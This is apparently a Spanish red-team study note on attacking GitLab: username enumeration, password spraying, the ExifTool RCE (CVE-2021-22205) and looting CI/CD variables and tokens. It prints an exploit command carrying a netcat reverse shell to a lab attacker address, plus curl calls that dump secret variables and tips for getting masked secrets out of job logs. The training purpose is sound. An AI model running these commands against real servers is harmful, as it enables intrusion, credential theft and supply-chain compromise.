---
tags:
  - Web/Red-Team
  - GitLab
  - Pentesting/Explotacion
Descripción: "GitLab acumula cientos de CVEs; varias graves llevan a RCE. Dos frentes: acceso por credenciales (enumeración + spraying → secretos) y RCE por CVE"
Fecha de actualización: 2026-12-14
Nota previa: "[[00 - Descubrimiento y enumeración de GitLab]]"
Nota siguiente: "[[02 - Detección y evasión en GitLab]]"
Area: "[[Common Applications.base|Common Applications]]"
---

GitLab acumula cientos de CVEs; varias graves llevan a RCE. Dos frentes: **acceso por credenciales** (enumeración + spraying → secretos) y **RCE por CVE**.

# Enumeración de usuarios + password spraying

GitLab no considera vulnerabilidad la enumeración de usuarios (así lo dice en su HackerOne), pero es útil: `/users/sign_up` distingue usuarios existentes. Un script lo automatiza:

```shell-session
$ ./gitlab_userenum.sh --url http://gitlab.inlanefreight.local:8081/ --userlist users.txt
[+] The username root exists!
[+] The username bob exists!
```

Con la lista → *spraying* controlado (`Welcome1`, `Password123`) o reutilización de credenciales de leaks. <mark style="background: #FFB8EBA6;">Ojo al *lockout*</mark>: por defecto **10 intentos → bloqueo de 10 min** (`config.maximum_attempts`/`unlock_in`; configurable por UI desde 16.6).

# RCE por ExifTool — CVE-2021-22205

> [!important]+ La CVE que hay que conocer
> GitLab CE **≤ 13.10.2** sufre RCE porque pasa las imágenes subidas a una versión vulnerable de **ExifTool** (parser DjVu). <mark style="background: #FF5582A6;">La variante **no autenticada** (CVE-2021-22205, CVSS **10.0**, parcheada en 13.10.3/13.9.6/13.8.8) fue masivamente explotada</mark> (ransomware, botnets). El PoC autenticado (sirve con una cuenta de auto-registro):

```shell-session
$ python3 gitlab_13_10_2_rce.py -t http://gitlab.inlanefreight.local:8081 -u mrb3n -p password1 \
    -c 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 10.10.14.15 8443 >/tmp/f'
[+] RCE Triggered !!
# → shell como el usuario git
```

Módulo de Metasploit: `exploit/multi/http/gitlab_exif_rce`.

# CI/CD: dónde está el valor real

Con una cuenta, antes de pensar en exploits, esto es lo que hay que mirar. <mark style="background: #ADCCFFA6;">Las variables de CI/CD son el almacén de credenciales de GitLab</mark>, con la misma lógica que el de [[01 - Ataques a Jenkins|Jenkins]]: el pipeline necesita autenticarse contra nube, registros y servidores, así que las credenciales están guardadas y son recuperables.

```shell-session
# Variables a nivel de proyecto y de grupo
$ curl -s --header "PRIVATE-TOKEN: $T" "$G/api/v4/projects/$ID/variables" | jq
$ curl -s --header "PRIVATE-TOKEN: $T" "$G/api/v4/groups/$GID/variables" | jq

# Runners registrados: dónde se ejecutan los pipelines
$ curl -s --header "PRIVATE-TOKEN: $T" "$G/api/v4/runners/all" | jq '.[] | {id,description,tag_list,online}'
```

## Protegida, enmascarada, y por qué no basta

GitLab marca cada variable con dos atributos que suenan a seguridad y no lo son del todo:

| Atributo | Qué hace de verdad |
| - | - |
| `masked` | <mark style="background: #FFB8EBA6;">Oculta el valor **en el log del job**</mark>, sustituyéndolo por `[MASKED]`. No impide usarlo |
| `protected` | Solo se expone a jobs de ramas o etiquetas **protegidas** |

El enmascarado es cosmético desde el punto de vista del atacante: <mark style="background: #FF5582A6;">la variable sigue estando en el entorno del job</mark>, así que cualquier job que puedas ejecutar la tiene disponible. Y el enmascarado se aplica por coincidencia literal, así que transformar el valor —codificarlo, partirlo, invertirlo— lo saca del log intacto.

La protección por rama sí es una barrera real, y es la que define el objetivo: para llegar a las variables protegidas hay que poder ejecutar un pipeline en una rama protegida, lo que requiere permisos de *maintainer* o una política de protección mal configurada.

> [!important]+
> La pregunta operativa no es "¿qué variables hay?" sino <mark style="background: #8000E1A6;">"¿en qué ramas puedo hacer que se ejecute un pipeline?"</mark>. Un `.gitlab-ci.yml` es código que la organización ejecuta en su propia infraestructura por diseño; quien pueda escribir en una rama con pipeline habilitado tiene ejecución en el runner, exactamente igual que `Job/Configure` en Jenkins. No es una vulnerabilidad: es cómo funciona el producto.
>
> Y de ahí sale la pregunta siguiente, que es la que decide el alcance: **qué tipo de runner** ejecuta ese pipeline. Un *shell executor* ejecuta directamente en el host; un *docker executor* con el socket de Docker montado permite escapar al host; uno con `privileged = true` también. Un runner compartido entre proyectos extiende el problema a todos ellos.

## `CI_JOB_TOKEN` y los tokens de despliegue

Cada job recibe un `CI_JOB_TOKEN` en su entorno, con permisos sobre la API del propio proyecto y, según la configuración de *allowlist*, sobre otros. Junto con los *deploy tokens* y los *personal access tokens* que suelen aparecer en las variables, es la vía de movimiento lateral **dentro** de GitLab: de un proyecto al siguiente, sin tocar ninguna credencial externa.

# Secretos en repos (post-acceso)

Con acceso, saquear repos e historial: credenciales, claves SSH, API keys, y **variables de CI/CD** (`Settings → CI/CD → Variables`). Los pipelines ejecutan comandos en los runners → pivote a la infraestructura. Herramientas: `gitleaks`, `trufflehog`.

> [!info]+ Modernización
> Más CVEs relevantes: **CVE-2022-2884** (RCE auth vía import de GitHub), **CVE-2023-2825** (*path traversal* → lectura de ficheros). GitLab es objetivo top de red team por su rol en la **cadena de suministro** — comprometerlo es acceder al código y despliegues de toda la organización. `nuclei -tags gitlab` para versión↔CVE.

Lo que GitLab registra de cada una de estas acciones, en [[02 - Detección y evasión en GitLab]]; las herramientas con su uso real, en [[03 - Arsenal de herramientas para GitLab]].

> [!info]+ Fuentes
> - [GitLab — CI/CD variables](https://docs.gitlab.com/ci/variables/) (atributos `masked` y `protected`, y el aviso de que el enmascarado solo afecta al log) · [Predefined variables](https://docs.gitlab.com/ci/variables/predefined_variables/) para `CI_JOB_TOKEN` · [Runner executors](https://docs.gitlab.com/runner/executors/) y [Docker executor](https://docs.gitlab.com/runner/executors/docker/) para `privileged` · [Protected branches](https://docs.gitlab.com/user/project/repository/branches/protected/) · [Deploy tokens](https://docs.gitlab.com/user/project/deploy_tokens/).
> - [GitLab — Security releases](https://about.gitlab.com/releases/categories/releases/) para el mapeo versión → CVE.
> - Consultado 2026-12-14.
